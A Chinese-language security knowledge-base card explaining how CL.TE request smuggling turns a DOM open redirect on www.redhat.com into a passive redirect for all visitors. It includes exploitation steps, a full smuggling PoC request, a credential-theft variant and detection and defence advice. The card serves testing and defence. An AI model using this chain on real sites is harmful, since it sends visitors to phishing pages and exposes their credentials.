---
id: web-generic-open-redirect-smuggling-301-query-injection-dom-redirect
title: 请求走私把服务端 301 塞给受害者请求：Location 相对路径注入查询串，激活需要参数出现在 URL 的 DOM 型开放重定向
type: scenario
domain: web
path: web/generic/open-redirect
technique: request-smuggling-301-query-injection-dom-open-redirect
tags:
- http-smuggling
- open-redirect
- dom-based
- response-queue-poisoning
- '301'
- query-injection
- cl-te
- http1
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1285
  verified_at: '2026-12-15T04:32:11+08:00'
  notes: 已对照原文及图片核对：走私 301 注入 redir 查询串激活 DOM 重定向，外层 Content-Length 122 经字节核算一致；未复现
url: /docs/web/generic/open-redirect/web-generic-open-redirect-smuggling-301-query-injection-dom-redirect/
draft: false
kb_aliases:
- 走私激活 DOM 开放重定向
- smuggling DOM-based open redirect
- 301 注入 redir 参数
- 相对 Location 查询串注入
- smuggle server redirect DOM redirect
---

## 一句话结论

站点有一个 DOM 型开放重定向页（JS 读 `redir` 查询参数并 `document.location = destination`，过滤不严），常规利用要诱使受害者点击带参数的链接；利用请求走私把一个服务端生成的 `301`（`Location: ../assets/idx?redir=//redhat.com@evil.net/`）作为受害者普通请求的响应返回，受害者浏览器被重定向到该 URL 并执行 DOM 跳转，把"需点击"的 DOM 开放重定向变成对所有访客的被动跳转。

## 原理

- DOM 型开放重定向页（案例为 `www.redhat.com/assets/idx`）：页面 JS 调 `getQueryParam('redir')`，做不严的过滤后 `document.location = destination`；`//redhat.com@evil.net/` 这类带 `@` 的协议相对 URL 被解析为 userinfo=redhat.com、host=evil.net，最终跳到攻击者域。
- 普通利用需要让受害者浏览器访问 `https://www.redhat.com/assets/idx?redir=...`，即要诱导点击攻击者构造的链接。
- 站点另有一个服务端跳转端点（搜索端点的 `dest` 参数）：`POST /search?dest=../assets/idx?redir=//redhat.com@evil.net/` 返回 `301`，`Location: ../assets/idx?redir=//redhat.com@evil.net/`。
- 请求走私（本例外层 CL.TE：前端按 `Content-Length: 122` 截断在 `x=`，后端按 chunked 在 `0` 块结束）把 `POST /search?...` 藏进外层请求体后，后端把它当作连接上的新请求处理并生成 301；前端把该 301 按响应顺序交给它的第二个请求（受害者的 `GET /en/solutions`）。
- 受害者浏览器对相对 Location 做解析：以 `/en/solutions` 为基准，`../assets/idx?...` 归一化为 `/assets/idx?redir=...`，于是浏览器真的导航到了带攻击者参数的 DOM 重定向页，脚本随即把受害者送到 `evil.net`。
- 为什么成立：走私控制了"受害者收到哪个响应"；服务端 301 把攻击者控制的查询串原样放进 `Location`，从而绕开"redir 参数必须出现在受害者当前 URL"的限制——现在它确实出现在受害者导航后的 URL 里了。

## 触发条件

- 存在请求走私原语，前后端对请求长度解析不一致（本例为 CL.TE）。
- 站点存在基于查询参数的服务端 301/302 跳转端点，且能通过参数构造出带查询串的相对 Location（如 `dest=../assets/idx?redir=...`）。
- 站点存在从查询参数取目标并 `document.location` 的 DOM 型跳转页，过滤不严（接受 `//user@host` 或协议相对 URL）。
- 受害者会通过同一前端连接发出普通 GET 请求，且浏览器会跟随 301。

## 利用步骤

1. 找 DOM 开放重定向：构造 `/assets/idx?redir=//redhat.com@evil.net/`，确认页面 JS 读取 redir 并跳转到 evil.net。
2. 找服务端重定向端点：搜索端点的 `dest` 参数能生成 301，尝试 `dest=../assets/idx?redir=//redhat.com@evil.net/`，确认 `Location: ../assets/idx?redir=//redhat.com@evil.net/`。
3. 构造走私包：外层 `POST /css/style.css` 带 `Content-Length: 122` 与 `Transfer-Encoding: chunked`，正文 `0` 块后放内层 `POST /search?dest=../assets/idx?redir=//redhat.com@evil.net/ HTTP/1.1` + `Host` + `Content-Length: 15` + `x=`，使紧随其后的正常请求（受害者的 `GET /en/solutions`）被拼过来。
4. 发送后，紧跟的正常 GET 的响应变成 301，Location 指向 `/assets/idx?redir=...`；浏览器跟随该 301 即触发 DOM 跳转到攻击者域。
5. 验证可用自己同一连接上的第二个请求复现；随后把 `redir` 设为钓鱼/凭据窃取页面。

## PoC

```http
POST /css/style.css HTTP/1.1
Host: www.redhat.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 122
Transfer-Encoding: chunked

0

POST /search?dest=../assets/idx?redir=//redhat.com@evil.net/ HTTP/1.1
Host: www.redhat.com
Content-Length: 15

x=GET /en/solutions HTTP/1.1
Host: www.redhat.com
```

受害者收到的响应：

```http
HTTP/1.1 301 Found
Location: ../assets/idx?redir=//redhat.com@evil.net/
```

说明：`Content-Length: 122` 恰等于 `0\r\n\r\n` + 内层 POST 首部 + `x=` 的字节数；内层 `Content-Length: 15` 吸收紧随请求行的前 15 字节，使后端把 smuggled POST 的 301 作为第二个响应返回、前端按响应顺序交给自己发出的第二个请求。浏览器按 `/en/solutions` 解析相对 Location 到 `/assets/idx?redir=...` 后，页面内 `document.location = getQueryParam('redir')` 把它送到 evil.net。PoC 为案例报文整理，未在本机执行，仅用于授权测试。

## 变体与关联

- 关联：[[web-generic-open-redirect-smuggled-host-header-301]]（走私 + Host 头 301 开放重定向；本卡不依赖攻击者 Host，而是借服务端相对跳转把查询串注入受害者导航 URL）、[[web-generic-cache-poisoning-smuggling-redirect-static-asset]]（301 被缓存投毒）、[[web-generic-http-smuggling-reflected-xss-delivery]]（同为走私控制受害者响应）、[[web-generic-xss-dom-js-scheme-navigation-sink]]（DOM 跳转 sink）。
- 变体：服务端跳转可用任意 `dest`/`redirect`/`return` 参数；相对 Location 也可换成绝对站内 URL。DOM 页的 `redir` 可换成读 `location.search`/`location.hash` 的其他参数。
- 变体：服务端跳转是 302/303/307 同样生效；受害者请求是 POST 时，307 会让浏览器把 POST body 重发到新目的地（可用于让登录表单明文重发到攻击者域）。
- 边界：DOM 页过滤严格、服务端跳转端点校验目标、前后端不复用连接、或浏览器不跟随相对 Location 时，链不成立。

## 检测与防御

- 检测：同一连接上出现多响应错位；响应 301 的 Location 含非常规查询参数；访问日志中 301 的目标与前一个请求的路径不匹配；DOM 跳转页的 `redir` 参数出现在非用户点击的流量中。
- 防御：前后端统一解析、拒绝 CL+TE 并存与畸形 TE；前端到后端禁用连接复用；服务端跳转端点对目标做严格白名单（只允许站内路径且不含查询串）；DOM 跳转页对目标做严格校验（只允许同源路径、拒绝 `//`、`@`、scheme）；重定向响应加 `Cache-Control: no-store`。
- 加固：全站禁止把用户可控参数拼进 Location 的查询串；设置 CSP `navigate-to 'self'`（支持时）限制跳转到外域。
